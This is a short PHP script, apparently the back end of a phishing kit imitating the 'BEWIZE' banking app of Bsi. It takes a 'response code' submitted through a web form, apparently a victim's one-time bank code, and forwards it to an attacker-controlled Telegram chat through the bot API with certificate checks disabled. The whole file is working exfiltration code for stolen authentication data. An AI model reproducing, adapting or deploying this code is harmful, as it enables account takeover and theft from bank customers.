<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia dan mendefinisikan $id_bot serta $telegram_id
include "./send.php";

// Cek apakah variabel bot sudah terdefinisi
if (!isset($id_bot) || !isset($telegram_id)) {
    error_log("Error: Variabel \$id_bot atau \$telegram_id tidak ditemukan di send.php");
    exit;
}

// Ambil data dari form
$respon = isset($_POST['respon']) ? $_POST['respon'] : 'Kosong';

// Bersihkan karakter yang mungkin mengganggu
$respon = preg_replace('/[\r\n\t]/', ' ', $respon);

// Format Pesan
$message = "<b>BEWIZE by Bsi</b>\n\n";
$message .= "<b>Kode Respon</b>: <code>" . htmlspecialchars($respon) . "</code>";

// Fungsi Kirim Telegram
function sendMessage($telegram_id, $text, $id_bot) {
    $url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage";
    
    $data = [
        'chat_id' => $telegram_id,
        'text' => $text,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($httpCode != 200) {
        error_log("Telegram Error: " . $result);
        return false;
    }
    return true;
}

// Kirim pesan ke Telegram
sendMessage($telegram_id, $message, $id_bot);

// Balas ke JavaScript
echo json_encode(['status' => 'success']);
?>
